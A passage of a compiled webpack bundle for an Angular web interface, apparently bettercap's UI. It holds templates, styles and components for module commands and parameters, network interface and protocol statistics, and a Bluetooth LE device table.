session.env.data | keyvalue | search: omnibar.query\">\n                <th width=\"1%\">{{ val.key }}</th>\n                <td>\n                  <div class=\"input-group\">\n                    <input type=\"text\" class=\"form-control form-control-sm param-input\" name=\"{{ val.key }}\"\n                      id=\"{{ val.key }}\" [(ngModel)]=\"val.value\" readonly />\n                  </div>\n                </td>\n              </tr>\n            </tbody>\n          </table>\n        </div>\n      </div>\n\n    </div>\n\n    <div *ngIf=\"curMod === 1\" class=\"container-fluid shadow-sm\">\n\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <h4>Interfaces</h4>\n\n          <table class=\"table table-sm table-dark\">\n            <tbody>\n              <ng-container *ngFor=\"let iface of api.session.interfaces | search: omnibar.query\">\n                <tr>\n                  <td width=\"1%\" class=\"nowrap\">\n                    <span class=\"badge badge-secondary\" style=\"margin-right: 5px\">{{ iface.name }}</span>\n                    <small class=\"text-muted\">{{ iface.flags }}</small>\n                  </td>\n                  <td>\n                    <span *ngIf=\"iface.mac != '0'\">\n                      {{ iface.mac | uppercase }}\n                      <small class=\"text-muted\" *ngIf=\"iface.vendor\">{{ iface.vendor }}</small>\n                    </span>\n                  </td>\n                </tr>\n                <tr *ngIf=\"iface.addresses.length == 0\">\n                  <td colspan=\"2\" style=\"padding-left:50px\">\n                    <span class=\"text-muted\">not connected</span>\n                  </td>\n                </tr>\n                <tr *ngFor=\"let a of iface.addresses\">\n                  <td colspan=\"2\" style=\"padding-left:50px\">\n                    {{ a.address }} <small class=\"text-muted\">{{ a.type }}</small>\n                  </td>\n                </tr>\n              </ng-container>\n            </tbody>\n          </table>\n\n        </div>\n      </div>\n\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <h4>Packets per Protocol</h4>\n\n          <table class=\"table table-dark table-sm\">\n            <tbody>\n              <tr *ngFor=\"let proto of session.packets.protos | keyvalue | search: omnibar.query\">\n                <th width=\"10%\">{{ proto.key }}</th>\n                <td>\n                  <ngb-progressbar type=\"info\" [value]=\"proto.value\" [max]=\"pktTot\">\n                    {{ proto.value }}\n                  </ngb-progressbar>\n                </td>\n              </tr>\n            </tbody>\n          </table>\n        </div>\n      </div>\n\n    </div>\n\n\n\n    <div *ngIf=\"curMod !== 0 && curMod !== 1\" class=\"container-fluid shadow-sm\">\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <p class=\"mod-description\">\n            {{ curMod.description }}\n          </p>\n          <a (click)=\"api.settings.pinToggle(curMod.name)\"\n            ngbTooltip=\"{{ api.settings.isPinned(curMod.name) ? 'Unpin' : 'Pin' }} this module to the navigation bar.\"\n            style=\"cursor:pointer;margin-right: 15px\">\n            <i class=\"fas fa-thumbtack shadow\"\n              [ngStyle]=\"{'transform': api.settings.isPinned(curMod.name) ? 'rotate(45deg)' : ''}\"></i>\n          </a>\n          <span *ngIf=\"curMod.running\" class=\"badge badge-success\">\n            Running\n          </span>\n          <span *ngIf=\"!curMod.running\" class=\"badge badge-danger\">\n            Not running\n          </span>\n          <hr />\n        </div>\n      </div>\n\n      <div *ngIf=\"successMessage\" class=\"row\">\n        <div class=\"col-12\">\n          <div class=\"alert alert-dismissable fade show alert-success\" role=\"alert\">\n            {{ successMessage }}\n            <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\n              <span aria-hidden=\"true\">&times;</span>\n            </button>\n          </div>\n        </div>\n      </div>\n\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <h4>Commands</h4>\n\n          <p *ngIf=\"(curMod.handlers | json) == '{}'\">No commands available for this module.</p>\n\n          <div *ngFor=\"let cmd of curMod.handlers | search: omnibar.query\" class=\"form-group\">\n            <label>\n              <button class=\"btn btn-sm badge badge-pill badge-warning\" (click)=\"showCommandModal(cmd)\">\n                <i class=\"fas fa-play\"></i>\n                {{cmd.name}}\n              </button>\n            </label>\n            <p class=\"form-text text-muted\">{{ cmd.description }}</p>\n          </div>\n        </div>\n      </div>\n\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <h4>Parameters</h4>\n\n          <p *ngIf=\"(curMod.parameters | json) == '{}'\">No parameters available for this module.</p>\n\n          <div *ngFor=\"let p of curMod.parameters | keyvalue | search: omnibar.query\" class=\"form-group\">\n            <label for=\"{{ p.key }}\">\n              {{p.key}}\n            </label>\n            <p class=\"form-text text-muted\">{{ p.value.description }}</p>\n\n            <div class=\"input-group\">\n              <input type=\"text\" class=\"form-control form-control-sm param-input\" name=\"{{p.key}}\" id=\"{{p.key}}\"\n                (keyup.enter)=\"saveParam(p.value)\" [(ngModel)]=\"p.value.current_value\" />\n\n              <div class=\"input-group-append\">\n                <button class=\"btn btn-sm btn-dark\" type=\"button\" (click)=\"saveParam(p.value)\">\n                  <i class=\"far fa-save\"></i>\n                </button>\n              </div>\n            </div>\n\n          </div>\n        </div>\n      </div>\n    </div>\n\n  </div>\n</div>\n\n<div id=\"commandModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"commandModalTitle\"\n  [ngModel]=\"curCmd\" name=\"fieldName\" ngDefaultControl>\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\" id=\"commandModalTitle\">\n          <h6>{{ curCmd.name }}</h6>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doRunCommand()\">\n          <p class=\"form-text text-muted\">\n            {{ curCmd.description }}\n          </p>\n          <div *ngFor=\"let token of curCmd.tokens\" class=\"form-group\">\n            <label for=\"tok{{ token.id }}\">{{ token.label }}</label>\n            <input type=\"text\" id=\"tok{{ token.id }}\" class=\"form-control param-input\" value=\"\">\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-sm btn-warning\">\n              <i class=\"fas fa-play\"></i> Run\n            </button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>"

/***/ }),

/***/ "./src/app/components/advanced/advanced.component.scss":
/*!*************************************************************!*\
  !*** ./src/app/components/advanced/advanced.component.scss ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.nav-link {\n  cursor: pointer;\n}\n\n.nav-pills .nav-link {\n  border-radius: none;\n  border: none;\n  color: #fff;\n  font-size: 15px;\n  background-color: #32383e;\n}\n\n.nav-pills .nav-link.active, .nav-pills .show > .nav-link {\n  border-radius: 0;\n  border: none;\n  color: #aaa;\n  background-color: #212529;\n}\n\n.mod-nav {\n  margin-right: 0;\n  padding-right: 0;\n}\n\np.mod-description {\n  font-size: 1rem;\n}\n\ndiv.mod-content {\n  padding-top: 12px;\n  background-color: #212529;\n  color: #fff;\n}\n\ninput.param-input {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvYWR2YW5jZWQvYWR2YW5jZWQuY29tcG9uZW50LnNjc3MiLCJzcmMvYXBwL2NvbXBvbmVudHMvYWR2YW5jZWQvYWR2YW5jZWQuY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDSSxlQUFBO0FDQ0o7O0FERUE7RUFDSSxtQkFBQTtFQUNBLFlBQUE7RUFDQSxXQUFBO0VBQ0EsZUFBQTtFQUNBLHlCQUFBO0FDQ0o7O0FERUE7RUFDSSxnQkFBQTtFQUNBLFlBQUE7RUFDQSxXQUFBO0VBQ0EseUJBQUE7QUNDSjs7QURHQTtFQUNJLGVBQUE7RUFDQSxnQkFBQTtBQ0FKOztBREdBO0VBQ0ksZUFBQTtBQ0FKOztBREdBO0VBQ0ksaUJBQUE7RUFDQSx5QkFBQTtFQUNBLFdBQUE7QUNBSjs7QURHQTtFQUNJLHNCQUFBO0VBQ0EseUJBQUE7RUFDQSxXQUFBO0FDQUoiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2FkdmFuY2VkL2FkdmFuY2VkLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiKi5uYXYtbGluayB7XG4gICAgY3Vyc29yOiBwb2ludGVyO1xufVxuXG4ubmF2LXBpbGxzIC5uYXYtbGluayB7XG4gICAgYm9yZGVyLXJhZGl1czogbm9uZTtcbiAgICBib3JkZXI6IG5vbmU7XG4gICAgY29sb3I6ICNmZmY7XG4gICAgZm9udC1zaXplOiAxNXB4O1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMzMjM4M2U7XG59XG5cbi5uYXYtcGlsbHMgLm5hdi1saW5rLmFjdGl2ZSwgLm5hdi1waWxscyAuc2hvdz4ubmF2LWxpbmsge1xuICAgIGJvcmRlci1yYWRpdXM6IDA7XG4gICAgYm9yZGVyOiBub25lO1xuICAgIGNvbG9yOiAjYWFhO1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG59XG5cblxuLm1vZC1uYXYge1xuICAgIG1hcmdpbi1yaWdodDogMDtcbiAgICBwYWRkaW5nLXJpZ2h0OiAwO1xufVxuXG5wLm1vZC1kZXNjcmlwdGlvbiB7XG4gICAgZm9udC1zaXplOiAxcmVtO1xufVxuXG5kaXYubW9kLWNvbnRlbnQge1xuICAgIHBhZGRpbmctdG9wOiAxMnB4O1xuICAgIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG4gICAgY29sb3I6ICNmZmY7XG59XG5cbmlucHV0LnBhcmFtLWlucHV0IHtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiMzMzM7IFxuICAgIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7IFxuICAgIGNvbG9yOiAjYWFhO1xufVxuIiwiKi5uYXYtbGluayB7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cblxuLm5hdi1waWxscyAubmF2LWxpbmsge1xuICBib3JkZXItcmFkaXVzOiBub25lO1xuICBib3JkZXI6IG5vbmU7XG4gIGNvbG9yOiAjZmZmO1xuICBmb250LXNpemU6IDE1cHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMjM4M2U7XG59XG5cbi5uYXYtcGlsbHMgLm5hdi1saW5rLmFjdGl2ZSwgLm5hdi1waWxscyAuc2hvdyA+IC5uYXYtbGluayB7XG4gIGJvcmRlci1yYWRpdXM6IDA7XG4gIGJvcmRlcjogbm9uZTtcbiAgY29sb3I6ICNhYWE7XG4gIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG59XG5cbi5tb2QtbmF2IHtcbiAgbWFyZ2luLXJpZ2h0OiAwO1xuICBwYWRkaW5nLXJpZ2h0OiAwO1xufVxuXG5wLm1vZC1kZXNjcmlwdGlvbiB7XG4gIGZvbnQtc2l6ZTogMXJlbTtcbn1cblxuZGl2Lm1vZC1jb250ZW50IHtcbiAgcGFkZGluZy10b3A6IDEycHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMyMTI1Mjk7XG4gIGNvbG9yOiAjZmZmO1xufVxuXG5pbnB1dC5wYXJhbS1pbnB1dCB7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMzM7XG4gIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7XG4gIGNvbG9yOiAjYWFhO1xufSJdfQ== */"

/***/ }),

/***/ "./src/app/components/advanced/advanced.component.ts":
/*!***********************************************************!*\
  !*** ./src/app/components/advanced/advanced.component.ts ***!
  \***********************************************************/
/*! exports provided: AdvancedComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AdvancedComponent", function() { return AdvancedComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ../../../environments/environment */ "./src/environments/environment.ts");







var AdvancedComponent = /** @class */ (function () {
    function AdvancedComponent(api, sortService, route, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.route = route;
        this.omnibar = omnibar;
        this.modules = [];
        this.environment = _environments_environment__WEBPACK_IMPORTED_MODULE_6__["environment"];
        this.successMessage = '';
        this.curTab = 0;
        this.curMod = 0;
        this.curCmd = {
            name: '',
            description: '',
            parser: '',
            tokens: []
        };
        this.pktTot = 0;
        this.update(this.api.session);
    }
    AdvancedComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.route.paramMap.subscribe(function (params) {
            _this.curMod = _this.api.module(params.get("module")) || _this.curMod;
        });
        var modname = this.route.snapshot.paramMap.get("module");
        if (modname) {
            this.curMod = this.api.module(modname) || this.curMod;
        }
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    AdvancedComponent.prototype.ngOnDestroy = function () {
    };
    AdvancedComponent.prototype.saveParam = function (param) {
        this.successMessage = '';
        var val = param.current_value;
        if (param.validator != "") {
            var validator = new RegExp(param.validator);
            if (validator.test(val) == false) {
                this.api.onCommandError.emit({
                    error: "Value " + val +
                        " is not valid for parameter '" + param.name +
                        "' (validator: '" + param.validator + "')"
                });
                return;
            }
        }
        if (val == "") {
            val = '""';
        }
        this.api.cmd("set " + param.name + " " + val);
        this.successMessage = "Parameter " + param.name + " successfully updated.";
    };
    AdvancedComponent.prototype.showCommandModal = function (cmd) {
        /*
         * Command handlers can be in the form of:
         *
         * cmd.name on
         *
         * in which case we can just go ahead and run it, or:
         *
         * cmd.name PARAM OPTIONAL?
         *
         * in which case we need input from the user.
         */
        this.curCmd = cmd;
        this.curCmd.tokens = cmd.name
            .replace(', ', ',') // make lists a single item
            .split(' ') // split by space
            .filter(function (token) { return (token == token.toUpperCase()); }) // only select the uppercase tokens
            .map(function (token) { return ({
            // replace stuff that can be bad for html attributes
            label: token.replace(/[^A-Z0-9_,]+/g, " ").trim(),
            id: token.replace(/[\W_]+/g, ""),
        }); });
        if (this.curCmd.tokens.length == 0) {
            this.api.cmd(this.curCmd.name);
        }
        else {
            $('#commandModal').modal('show');
        }
    };
    AdvancedComponent.prototype.doRunCommand = function () {
        var compiled = this.curCmd.name.split(' ')[0];
        var tokens = this.curCmd.tokens;
        for (var i = 0; i < tokens.length; i++) {
            var val = $('#tok' + tokens[i].id).val();
            compiled += ' ' + (val == "" ? '""' : val);
        }
        $('#commandModal').modal('hide');
        this.api.cmd(compiled);
    };
    AdvancedComponent.prototype.update = function (session) {
        if (this.curMod !== 0 && this.curMod !== 1) {
            this.curMod.running = this.api.module(this.curMod.name).running;
        }
        this.sortService.sort(session.modules, {
            field: 'name',
            direction: 'desc',
            type: ''
        });
        this.pktTot = 0;
        for (var proto in session.packets.Protos) {
            this.pktTot += session.packets.Protos[proto];
        }
        this.session = session;
        this.modules = session.modules;
    };
    AdvancedComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-advanced',
            template: __webpack_require__(/*! ./advanced.component.html */ "./src/app/components/advanced/advanced.component.html"),
            styles: [__webpack_require__(/*! ./advanced.component.scss */ "./src/app/components/advanced/advanced.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_4__["SortService"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["ActivatedRoute"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_5__["OmniBarService"]])
    ], AdvancedComponent);
    return AdvancedComponent;
}());



/***/ }),

/***/ "./src/app/components/alive.pipe.ts":
/*!******************************************!*\
  !*** ./src/app/components/alive.pipe.ts ***!
  \******************************************/
/*! exports provided: AlivePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AlivePipe", function() { return AlivePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var AlivePipe = /** @class */ (function () {
    function AlivePipe() {
    }
    AlivePipe.prototype.transform = function (item, ms) {
        var now = new Date().getTime(), seen = new Date(item.last_seen).getTime();
        return (now - seen) <= ms;
    };
    AlivePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'alive' })
    ], AlivePipe);
    return AlivePipe;
}());



/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\n  <table class=\"table table-dark table-sm\">\n    <thead>\n      <tr>\n        <th style=\"width:1%\" sortable-column=\"rssi\" sort-direction=\"asc\">RSSI</th>\n        <th style=\"width:1%\" class=\"nowrap\" sortable-column=\"mac\">MAC</th>\n        <th sortable-column=\"name\">Name</th>\n        <th sortable-column=\"vendor\">Vendor</th>\n        <th sortable-column=\"flags\">Flags</th>\n        <th style=\"width:1%\" sortable-column=\"connectable\">Connectable</th>\n        <th style=\"width:1%\" sortable-column=\"services\">Services</th>\n        <th style=\"width:1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\n      </tr>\n    </thead>\n    <tbody>\n\n      <tr *ngIf=\"devices.length == 0\">\n        <td colspan=\"7\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <ng-container *ngFor=\"let device of devices | search: omnibar.query\">\n        <tr *ngIf=\"!currDev || currDev.mac == device.mac\" [class.alive]=\"device | alive:100\">\n          <td>\n            <ui-signal-indicator [signalstrength]=\"device.rssi\"></ui-signal-indicator>\n          </td>\n          <td>\n            <div ngbDropdown [open]=\"visibleMenu == device.mac\">\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == device.mac ? null : device.mac)\">\n                {{ device.mac | uppercase }}\n              </button>\n              <div ngbDropdownMenu class=\"menu-dropdown\">\n                <ul>\n                  <li>\n                    <a (click)=\"visibleMenu = null; clipboard.copy(device.mac.toUpperCase())\">Copy</a>\n                  </li>\n                  <li>\n                    <a (click)=\"visibleMenu = null; setAlias(device)\">Set Alias</a>\n                  </li>\n                </ul>\n              </div>\n            </div>\n          </td>\n          \n          <td [class.empty]=\"!device.name && !device.alias\">\n            {{ (device.name ? device.name : device.alias ? '' : 'none') | unbash }}\n            <span *ngIf=\"device.alias\" (click)=\"setAlias(device)\" class=\"badge badge-pill badge-secondary\" style=\"cursor:pointer;\">\n              {{ device.alias }}\n            </span>\n          </td>\n\n          <td [class.empty]=\"!device.vendor\">{{ device.vendor ? device.vendor : 'unknown' }}</td>\n          <td [class.empty]=\"!device.flags\">{{ device.flags ? device.flags : 'none' }}</td>\n          <td align=\"center\">\n            <i class=\"fas fa-check\" *ngIf=\"device.connectable\" style=\"color:green\"></i>\n            <i class=\"fas fa-times\" *ngIf=\"!device.connectable\" style=\"color:red\"></i>\n          </td>\n          <td align=\"center\">\n            <span *ngIf=\"currScan && device.services.length == 0\" class=\"badge badge-warning\">\n              <span *ngIf=\"currScan.mac == device.mac\" ngbTooltip=\"Scanning ...\">\n                <span class=\"spinner-border spinner-border-sm\" role=\"status\" aria-hidden=\"true\"></span>\n              </span>\n              <span *ngIf=\"currScan.mac != device.mac\" ngbTooltip=\"Another device is being scanned ...\">\n                <i class=\"fas fa-eye\"></i>\n              </span>\n            </span>\n\n            <span *ngIf=\"device.services.length > 0\">\n              <span style=\"cursor:pointer;\" class=\"badge badge-danger\" (click)=\"currDev = (currDev ? null : device)\">\n                {{ device.services.length }}\n                <i *ngIf=\"!currDev\" class=\"fas fa-angle-right\"></i>\n                <i *ngIf=\"currDev && currDev.mac == device.mac\" class=\"fas fa-angle-down\"></i>\n              </span>\n            </span>\n\n            <span *ngIf=\"!currScan\" style=\"cursor:pointer; margin-left:5px\" class=\"badge badge-warning\" (click)=\"enumServices(device)\">\n              <i *ngIf=\"device.services.length == 0\" ngbTooltip=\"Scan\" class=\"fas fa-eye\"></i>\n              <i *ngIf=\"device.services.length > 0\" ngbTooltip=\"Refresh\" class=\"fas fa-sync-alt\"></i>\n            </span>\n          </td>\n          <td class=\"time\">{{ device.last_seen | date: 'HH:mm:ss' }}</td>\n        </tr>\n      </ng-container>\n    </tbody>\n  </table>\n\n  <table *ngIf=\"currDev\" class=\"table table-sm table-dark\">\n    <thead>\n      <tr>\n        <th>Handles</th>\n        <th>\n          <span class=\"badge badge-primary\" style=\"margin-right: 10px\">\n          Service\n          </span>\n          <i class=\"fas fa-chevron-right\"></i>\n          <span class=\"badge badge-secondary\" style=\"margin-left: 10px\">\n          Characteristics\n          </span>\n        </th>\n        <th>Properties</th>\n        <th>Data</th>\n        <th width=\"1%\"></th>\n      </tr>\n    </thead>\n    <tbody>\n      <ng-container *ngFor=\"let svc of currDev.services\">\n      <tr>\n        <td>\n          {{ svc.handle }}\n          <i class=\"fas fa-chevron-right\"></i>\n          {{ svc.end_handle }}\n        </td>\n        <td>\n          <span *ngIf=\"svc.name\">\n            <span class=\"badge badge-primary\" style=\"margin-right: 10px\">\n              {{ svc.name }}\n            </span>\n            <span class=\"text-muted\">{{ svc.uuid }}</span>\n          </span>\n          <span *ngIf=\"!svc.name\" class=\"badge badge-primary\">\n            {{ svc.uuid }}\n          </span>\n        </td>\n        <td></td>\n        <td></td>\n      </tr>\n      <tr *ngFor=\"let ch of svc.characteristics\">\n        <td style=\"padding-left:50px\">\n          <span class=\"text-muted\">{{ ch.handle }}</span>\n        </td>\n        <td style=\"padding-left:50px\"> \n          <span *ngIf=\"ch.name\">\n            <span class=\"badge badge-secondary\" style=\"margin-right: 10px\">\n              {{ ch.name }}\n            </span>\n            <span class=\"text-muted\">{{ ch.uuid }}</span>\n          </span>\n          <span *ngIf=\"!ch.name\" class=\"badge badge-secondary\">\n            {{ ch.uuid }}\n          </span>\n        </td>\n        <td>\n          {{ ch.properties.join(', ') | unbash }}\n        </td>\n        <td>\n          <span class=\"text-muted\">\n            {{ ch.data | unbash }}\n          </span>\n        </td>\n        <td>\n          <button *ngIf=\"ch.properties.join().indexOf('WRITE') != -1\" class=\"btn btn-sm btn-warning\" ngbTooltip=\"Write\" (click)=\"showWriteModal(currDev, ch)\">\n            write\n          </button>\n        </td>\n      </tr>\n      </ng-container>\n    </tbody>\n  </table>\n</div>\n\n<div id=\"writeModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"writeModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\" id=\"writeModalTitle\">\n          <h5>Write Data</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doWrite()\">\n          <div class=\"form-group row\">\n            <label for=\"writeMAC\" class=\"col-sm-1 col-form-label\">MAC</label>\n            <div class=\"col-sm\">\n              <input type=\"text\" class=\"form-control\" id=\"writeMAC\" value=\"\">\n            </div>\n          </div>\n          <div class=\"form-group row\">\n            <label for=\"writeUUID\" class=\"col-sm-1 col-form-label\">UUID</label>\n            <div class=\"col-sm\">\n              <input type=\"text\" class=\"form-control\" id=\"writeUUID\" value=\"\">\n            </div>\n          </div>\n          <div class=\"form-group row\">\n            <label for=\"writeData\" class=\"col-sm-1 col-form-label\">Data</label>\n            <div class=\"col-sm\">\n              <input type=\"text\" class=\"form-control\" id=\"writeData\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Write</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"inputModalTitle\"></h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doSetAlias()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvYmxlLXRhYmxlL2JsZS10YWJsZS5jb21wb25lbnQuc2NzcyJ9 */"

/***/ }),

/***/ "./src/app/components/ble-table/ble-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/ble-table/ble-table.component.ts ***!
  \*************************************************************/
/*! exports provided: BleTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "BleTableComponent", function() { return BleTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var BleTableComponent = /** @class */ (function () {
    function BleTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.devices = [];
        this.visibleMenu = "";
        this.currDev = null;
        this.currScan = null;
        this.sort = { field: 'rssi', direction: 'asc', type: '' };
        this.update(this.api.session);
    }
    BleTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.devices, event);
        });
    };
    BleTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    BleTableComponent.prototype.setAlias = function (dev) {
        $('#in').val(dev.alias);
        $('#inhost').val(dev.mac);
        $('#inputModalTitle').html('Set alias for ' + dev.mac);
        $('#inputModal').modal('show');
    };
    BleTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    BleTableComponent.prototype.enumServices = function (dev) {
        this.currScan = dev;
        this.api.cmd('ble.enum ' + dev.mac);
    };
    BleTableComponent.prototype.showWriteModal = function (dev, ch) {
        $('#writeMAC').val(dev.mac);
        $('#writeUUID').val(ch.uuid);
        $('#writeData').val("FFFFFF");
        $('#writeModal').modal('show');
    };
    BleTableComponent.prototype.doWrite = function () {
        var mac = $('#writeMAC').val();
